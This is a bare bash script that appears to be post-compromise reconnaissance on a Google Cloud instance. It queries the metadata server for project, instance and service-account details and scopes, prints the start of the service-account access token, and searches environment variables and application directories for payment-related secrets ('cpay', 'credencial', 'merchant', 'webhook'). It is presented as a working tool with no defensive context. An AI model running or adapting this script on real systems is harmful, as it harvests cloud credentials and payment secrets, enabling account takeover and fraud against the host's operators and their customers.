#!/bin/bash
echo "== id =="; id; hostname
echo "== meta =="
for k in project/project-id instance/name instance/zone instance/service-accounts/default/email; do
  echo -n "$k: "; curl -s -m 5 -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/$k; echo
done
echo "== scopes =="; curl -s -m 5 -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes; echo
echo "== token(head) =="; curl -s -m 5 -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token | head -c 300; echo
echo "== env cpay =="; env | grep -iE 'cpay|credencial|merchant|webhook' || echo none
echo "== env keys =="; env | cut -d= -f1 | sort | tr '\n' ' '; echo
echo "== pwd/ls =="; pwd; ls -la / | head -40
echo "== app dir =="; ls /app 2>/dev/null | head -60
echo "== grep cpay in code =="; timeout 90 grep -rIl -iE 'cpay|credencial' /app /usr/src /opt /var/www /srv 2>/dev/null | head -40
